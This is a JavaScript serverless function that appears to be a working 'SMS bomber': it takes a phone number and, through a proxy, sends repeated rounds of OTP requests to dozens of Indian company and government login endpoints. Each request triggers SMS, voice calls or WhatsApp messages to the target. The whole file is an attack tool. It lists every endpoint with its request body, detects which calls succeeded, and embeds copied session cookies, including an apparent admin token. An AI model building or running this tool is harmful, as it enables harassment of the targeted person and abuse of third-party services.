const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 2;
const BATCH_DELAY_MS = 1;

const PROXY_BASE = "https://bomber-proxy.thestudyspark.workers.dev";

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // === CALL APIs ===
a("Tata Capital Voice Call","Call","https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice","POST",{"Content-Type":"application/json"},J({"phone":n,"isOtpViaCallAtLogin":"true"})),
a("1MG Voice Call","Call","https://www.1mg.com/auth_api/v6/create_token","POST",{"Content-Type":"application/json"},J({"number":n,"otp_on_call":true})),
a("Swiggy Call Verification","Call","https://profile.swiggy.com/api/v3/app/request_call_verification","POST",{"Content-Type":"application/json"},J({"mobile":n})),
a("Flipkart Voice Call","Call","https://www.flipkart.com/api/6/user/voice-otp/generate","POST",{"Content-Type":"application/json"},J({"mobile":n})),
a("Zivame Voice Call","Call","https://api.zivame.com/v2/customer/login/send-otp","POST",{"Content-Type":"application/json"},J({"phone_number":n,"otp_type":"voice"})),

// === SMS APIs ===
a("Lenskart SMS","SMS","https://api-gateway.juno.lenskart.com/v3/customers/sendOtp","POST",{"Content-Type":"application/json"},J({"phoneCode":"+91","telephone":n})),
a("PharmEasy SMS","SMS","https://pharmeasy.in/api/v2/auth/send-otp","POST",{"Content-Type":"application/json"},J({"phone":n})),
a("Snitch SMS","SMS","https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2","POST",{"Content-Type":"application/json"},J({"mobile_number":`+91${n}`})),
a("ShipRocket SMS","SMS","https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send","POST",{"Content-Type":"application/json"},J({"mobileNumber":n})),
a("GoKwik SMS","SMS","https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","POST",{"Content-Type":"application/json"},J({"phone":n,"country":"in"})),
a("NewMe SMS","SMS","https://prodapi.newme.asia/web/otp/request","POST",{"Content-Type":"application/json"},J({"mobile_number":n,"resend_otp_request":true})),

// === WhatsApp APIs ===
a("KPN WhatsApp","WhatsApp","https://api.kpnfresh.com/s/authn/api/v1/otp-generate","POST",{"Content-Type":"application/json"},J({"notification_channel":"WHATSAPP","phone_number":{"country_code":"+91","number":n}})),
a("Rappi WhatsApp","WhatsApp","https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create","POST",{"Content-Type":"application/json"},J({"country_code":"+91","phone":n})),
a("Eka Care WhatsApp","WhatsApp","https://auth.eka.care/auth/init","POST",{"Content-Type":"application/json"},J({"payload":{"allowWhatsapp":true,"mobile":`+91${n}`},"type":"mobile"})),

// === Additional Working APIs ===
a("Wakefit SMS","SMS","https://api.wakefit.co/api/consumer-sms-otp/","POST",{"Content-Type":"application/json"},J({"mobile":n})),
a("Hungama OTP","SMS","https://communication.api.hungama.com/v1/communication/otp","POST",{"Content-Type":"application/json"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","device":"web"})),
a("Doubtnut","SMS","https://api.doubtnut.com/v4/student/login","POST",{"Content-Type":"application/json"},J({"phone_number":n,"language":"en"})),
a("PenPencil","SMS","https://api.penpencil.co/v1/users/resend-otp?smsType=1","POST",{"Content-Type":"application/json"},J({"organizationId":"5eb393ee95fab7468a79d189","mobile":n})),
a("BeepKart","SMS","https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp","POST",{"Content-Type":"application/json"},J({"phone":n,"city":362})),
a("Smytten","SMS","https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","POST",{"Content-Type":"application/json"},J({"phone":n,"email":"test@example.com"})),
a("MyHubble Money","SMS","https://api.myhubble.money/v1/auth/otp/generate","POST",{"Content-Type":"application/json"},J({"phoneNumber":n,"channel":"SMS"})),
a("Housing.com","SMS","https://login.housing.com/api/v2/send-otp","POST",{"Content-Type":"application/json"},J({"phone":n,"country_url_name":"in"})),
a("RentoMojo","SMS","https://www.rentomojo.com/api/RMUsers/isNumberRegistered","POST",{"Content-Type":"application/json"},J({"phone":n})),
a("Khatabook","SMS","https://api.khatabook.com/v1/auth/request-otp","POST",{"Content-Type":"application/json"},J({"phone":n,"app_signature":"wk+avHrHZf2"})),
a("Animall","SMS","https://animall.in/zap/auth/login","POST",{"Content-Type":"application/json"},J({"phone":n,"signupPlatform":"NATIVE_ANDROID"})),
a("Cosmofeed","SMS","https://prod.api.cosmofeed.com/api/user/authenticate","POST",{"Content-Type":"application/json"},J({"phone":n,"version":"1.4.28"})),
a("Spencer's","SMS","https://jiffy.spencers.in/user/auth/otp/send","POST",{"Content-Type":"application/json"},J({"mobile":n})),
a("Shopper's Stop","SMS","https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB","POST",{"Content-Type":"application/json"},J({"mobile":n,"type":"SIGNIN_WITH_MOBILE"})),
a("Lifestyle Stores","SMS","https://www.lifestylestores.com/in/en/mobilelogin/sendOTP","POST",{"Content-Type":"application/json"},J({"signInMobile":n,"channel":"sms"})),
a("PokerBaazi","SMS","https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp","POST",{"Content-Type":"application/json"},J({"mobile":n,"mfa_channels":"phno"})),
a("My11Circle","SMS","https://www.my11circle.com/api/fl/auth/v3/getOtp","POST",{"Content-Type":"application/json"},J({"mobile":n,"mfa_channels":"phno"})),
a("RummyCircle","SMS","https://www.rummycircle.com/api/fl/auth/v3/getOtp","POST",{"Content-Type":"application/json"},J({"mobile":n,"isPlaycircle":false})),
    a("Unacademy","SMS","https://unacademy.com/api/v3/user/user_check/?enable-email=true","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"country_code":"IN","otp_type":1,"email":"","send_otp":true,"is_un_teach_user":false})),
    a("Api","SMS","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1})),
    a("Oidc","SMS","https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"mobile_number":n,"client_id":"kisan-app"})),
    a("Bonziapi","SMS","https://bonziapi.bonzicart.com/api/v1/buyer/auth/send-otp","POST",{"accept":"application/json, text/plain, */*","content-type":"application/json"},J({"phone":n,"purpose":"signup","fullName":"Vict Vugt"})),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3ALk2ipPfvRyI9UqP1CSmZoWw218xnAY5W.1JseBAlTR%2FwvDewV11Len4Jyafxi8iiYB2caGyJjzR8; _cfuvid=aDjDYBbt900MytLtU4I4e3z2BoR9Kk4UFgEZOqiJJok-1797765825.831048-1.0.1.1-bjupdS_xWi4LHd0J.UhIO.YUqcTF.09ZdqMiNCm5Qbg; cf_clearance=CvNNTA58Iy-rvzg4Cy6A5qt8Ep_-jIss7Qd7hKRh9YWuiF5WtcWCWy78G8HXwiw65slCrXzUnLMC0cWMktI6E-tT7gB2EzLMxBiYzNUB_Aq_sfmjzBl3ODVUudhA6Pn6LaIC2W4N8NTnbjHkRRvw6Z8Ba64xOQEFgrhDsUt6-LXqoYrXe81SMZWxk6hT5Clqqk7BBYCdmdcUpfzPt34duruQZFa-fII6XI29omEXu2bFJGI0W5peKobIiMc9dHrPJRq1Rdna2_AIBh-lq5ryfBJKspsh73SiSmnLFY-3C0PURTz-v93PWPkDJZTR72d-rOLFSSH4NtseRUs5rqsuecr8frmyjUKQqdfnQdPQN0tzjy4vhPqv1lWMoWNFLRJ_Hot1FCEx3plAVfqpQD4bMOXjHEcWAYSFrNrdtgg7_flo2Bz92JRKwJ_KTXh2D1Ds9EyvQBQB6GvpxOwkbykT_Ug5tJfThSSCaGehI5Kfyz4HVAJ_HKVMUzZy3nNU6Bb1KCOlHeHI1Z1knUmUp8V1zjn0TM3dMXTr8sDQ1XuFRni3EB0YlpGaGwq1jQ6gqwAem0LV4JiWJvDJ2bCaXYarZJ7UbZECDkl03mX65iLO8tBm3oF5ULirFFQpZrPZ0hPwOS1349LkGqnhMYDElZGNRsqdUQqTkMuwZ9fKIkO3bO4uAsvrzRbqjIL7X-9CFRmT6o4KvDH5UAmfkWKQe7Jw6IDG2xeoMF1AzMo4LBu7-H2r4RTom6eanM1wKwMdUtsjsb8TBq0QF_Kw0P1Fsnq05Rm1m-rfBL8R2SoMRrLaOgJyiSWqnDdjte06SWTwKhuBrR-5cRcKTeCFOEmdQDWuMFq_h_KDnfouCkczFnz4tC5UU-bWtkjdjQXTqZi6suM2c0B1lWW4CJfMyRAI2Y_3YHL9qOdqC_QO0Zle2uAPUvi3CXG1ICkCJK5nP5IBygOE9N0rwi1IxjrZ0lm2v-4b2DQASSq7gPvnfvyftEAchReIjSouyOqk0KXeoVJH3Oeju1o1hYZ3ccpCjqE5obO7H2eYihj7z0DmYfNPwvx3pKVS6a7xBnUE1M6zg82YAg; __cf_bm=XybqQzUIa_Va6K6Iwjqae.QP.rMHsQGUpZl0LN1p7eo-1797765830.4749768-1.0.1.1-Y_ifRdpoe09_iv2oJJIzWxANfbGDJHM.eXsU0Q1Xzr8xOFumxeuI9_1qlnXZBi3xG9OXNOS2k2V8iv7jYQpc0MU1en3E2IfAAqfbx7X6Kc2x7U4vpC64tRi64zt3kAy5; _clsk=1auu95r%5E1797766226851%5E2%5E1%5Er.clarity.ms%2Fcollect","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/?srsltid=AY6E9616BYIA3qqJFLFdSxpDMWqrfaqcb-hrgzhPkxadQMWepy45VsJz","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("M","SMS","https://m.naaptol.com/faces/jsp/ajax/ajax.jsp","POST",{"accept":"application/json, text/javascript, */*; q=0.01","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","cookie":"JSESSIONID=server1_cookie~D1A8DCC321D5786CB4D75ABF906CCB8A.frontend_node1; NT-language=1; rzp_unified_session_id=UEHgtHXhzaCAdM; CAMPAIGN_COOKIE=5-Organic-Org-Organic; _gcl_au=1.1.624431314.1797766063; app-install-promo-popup-close=1","origin":"https://m.naaptol.com","referer":"https://m.naaptol.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","x-requested-with":"XMLHttpRequest"},`actionname=checkMobileUserExistsForTvApp&mobile=${n}`),
    a("Heromotocorp","SMS","https://www.heromotocorp.com/content/hero-aem-website/in/en-in/my-account/good-life.externalLogin.json","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","x-requested-with":"XMLHttpRequest","cookie":"affinity=\"854afb8a055bbc39\"; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_identity=CiYwNTU4NTI0MzMyMDczOTc4NTA0ODYyMDY5MzA1MjAwNjIxNDQ0MVIRCLXC8JepNBgCKgRJTkQxMAGgAcfC8JepNLABAPABtcLwl6k0; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_cluster=ind1; AMCV_154B7D2962E3DD940A495E75%40AdobeOrg=MCMID|05585243320739785048620693052006214441; JSESSIONID=node018nsv58ygdr1r1g8a7nsrtfc2f83.node0; s_vnc365=1829298331583%26vn%3D1; s_ivc=true; s_inv=0; s_ips=1029.6676025390625; s_tp=4685; __obref=bce78461-e8d4-4763-a13a-7e66b710cf9a; s_ppv=https%253A%252F%252Fwww.heromotocorp.com%252Fen-in%252Fmy-account%252Fgood-life.html%2C22%2C22%2C1029%2C2%2C15; s_nr30=1797762337056-New; s_tslv=1797762337062; _gcl_au=1.1.2090410916.1797762331.387527068.1797762344.1797762343","referer":"https://www.heromotocorp.com/en-in/my-account/good-life.html"},`mobileNumber=${n}`),
    a("Sujog","SMS","https://sujog.odisha.gov.in/user-otp/v1/_send?tenantId=od","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json;charset=UTF-8"},J({"RequestInfo":{"apiId":"Rainmaker","ver":".01","ts":"","action":"_send","did":"1","key":"","msgId":"20170310130900|en_IN","authToken":null},"otp":{"name":"Xehde","permanentCity":"od.cuttack","tenantId":"od","mobileNumber":n,"type":"register"}})),
    a("Api","SMS","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1})),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3AUuSDjqOpXlW9-td7LcMQ2WzEtJXUzyX5.CWnFt7ppApwQKQjWBUqVfKKCeUIjC8NNSbFWrKhsk3E","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Nobroker","SMS","https://www.nobroker.in/api/v3/account/otp/send?isOTPMandatory=true","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded"},`phone=${n}&countryCode=IN`),
    a("Marutisuzuki","SMS","https://www.marutisuzuki.com/app-service/api/v1/authenticate/send/otp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.marutisuzuki.com","referer":"https://www.marutisuzuki.com/subscribe/myaccount","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobile":n})),
    a("Hungama","SMS","https://chcommunication.api.hungama.com/v1/communication/otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.hungama.com","referer":"https://www.hungama.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","emailId":"","subject":"Register","priority":"1","device":"web","variant":"v1","templateCode":1})),
    a("Visitapp","SMS","https://api.getvisitapp.com/v3/new-auth/login-phone","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{"utmSource":"","utmCampaign":"Web LP - labs"},"emailCode":"","evId":""})),
    a("Refyne","SMS","https://prod-api.refyne.co.in/auth/v3/send-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"channel":"SMS","recipient":n})),
    a("CreditSea","SMS","https://backend.creditsea.com/api/v1/otp/generate-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","platform":"CREDITSEA"},J({"fName":null,"lName":null,"phoneNumber":n,"isWebUser":true})),
    a("IGP","SMS","https://www.igp.com/v2/loginSignup","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","x-requested-with":"XMLHttpRequest"},J({"email":"","mprefix":"91","mob":n,"cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false})),
    a("Vidyagram","SMS",`https://vidyagram.studybeepro.site/auth.php?action=send_otp&mobile=${n}`,"GET",{"accept":"*/*","accept-language":"en-US,en;q=0.9"}),
    a("Studypanda Vidyakul","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Studypanda Tarungrover","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Studypanda RWA","SMS",`https://studypanda.live/api/rwa/get/sendotp?phone=${n}&device_id=59ecd5fb-b744-4efd-bfb7-e35d4a375871`,"GET",{}),
    a("Api","WhatsApp","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1,"channel":"WHATSAPP"})),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("StudyPanda SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{})
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

function analyzeResponse(status, txt, ct) {
  const body = (txt || "").trim();
  const low = body.toLowerCase();

  if (status < 200 || status >= 300) return { ok: false, reason: `HTTP ${status}` };
  if (!body) return { ok: false, reason: "Empty body (2xx)" };
  if ((ct || "").includes("text/html") && !/otp|success/i.test(low)) return { ok: false, reason: "HTML page (not API)" };
  if (/"success"\s*:\s*false/i.test(body) || /"status"\s*:\s*false/i.test(body) || /"ok"\s*:\s*false/i.test(body)) return { ok: false, reason: "Soft fail (success:false)" };
  if (/"(error|err|message)"\s*:\s*"/i.test(body) && /invalid|not valid|failed|error|denied|expired|missing|required/i.test(low)) return { ok: false, reason: "Soft fail (error message)" };
  if (/^(invalid|error|failed|unauthorized|forbidden)/i.test(body)) return { ok: false, reason: "Soft fail (" + body.slice(0, 40) + ")" };
  return { ok: true };
}

async function call(cfg) {
  const t0 = Date.now();
  const u = new URL(cfg.url);

  const headers = new Headers(cfg.headers || {});
  headers.set("x-target-host", u.host);

  const opts = {
    method: cfg.method || "GET",
    headers,
    signal: AbortSignal.timeout(T),
  };

  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") {
    opts.body = cfg.body;
  }

  const targetUrl = PROXY_BASE + u.pathname + u.search;

  const r = await fetch(targetUrl, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  const ct = r.headers.get("content-type") || "";
  const verdict = analyzeResponse(r.status, txt, ct);

  if (!verdict.ok) {
    const e = new Error(verdict.reason);
    e.httpStatus = r.status;
    e.durationMs = ms;
    e.responseBody = txt.slice(0, 2000);
    throw e;
  }

  return { httpStatus: r.status, durationMs: ms, responseBody: txt.slice(0, 2000) };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  let delay = parseInt(url.searchParams.get("delay") || String(BATCH_DELAY_MS), 10);
  if (!Number.isFinite(delay) || delay < 0) delay = BATCH_DELAY_MS;
  if (delay > 5000) delay = 5000;

  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeeded = new Map();
      const failedFinal = [];
      let totalSent = 0;
      let totalFailed = 0;

      for (let round = 1; round <= rounds; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: allApis.length });
        const roundFailed = [];

        for (let i = 0; i < allApis.length; i += BATCH_SIZE) {
          const batch = allApis.slice(i, i + BATCH_SIZE);

          batch.forEach((cfg, j) => {
            send({ event: "request_start", round, index: i + j + 1, total: allApis.length, api: cfg.name });
          });

          const settled = await Promise.allSettled(batch.map(call));

          settled.forEach((o, j) => {
            const cfg = batch[j];
            const { base, endpoint } = splitUrl(cfg.url);

            if (o.status === "fulfilled") {
              totalSent++;
              const entry = {
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: o.value.httpStatus,
                durationMs: o.value.durationMs,
                response: o.value.responseBody,
                round,
              };
              const key = cfg.name + "|" + cfg.url;
              if (!succeeded.has(key)) succeeded.set(key, entry);
              send({ event: "result", status: "success", ...entry });
            } else {
              totalFailed++;
              const r = o.reason;
              const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
              roundFailed.push(cfg);
              send({
                event: "result", status: "failed",
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: r?.httpStatus ?? null,
                error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
                response: r?.responseBody || "",
                round,
              });
            }
          });

          const isLastBatch = i + BATCH_SIZE >= allApis.length;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastBatch && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        send({ event: "round_done", round, remaining: roundFailed.length });

        if (round === rounds) {
          for (const cfg of roundFailed) {
            const { base, endpoint } = splitUrl(cfg.url);
            failedFinal.push({
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
            });
          }
        }
      }

      send({
        event: "done",
        summary: {
          total: allApis.length * rounds,
          fulfilled: totalSent,
          rejected: totalFailed,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeeded.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
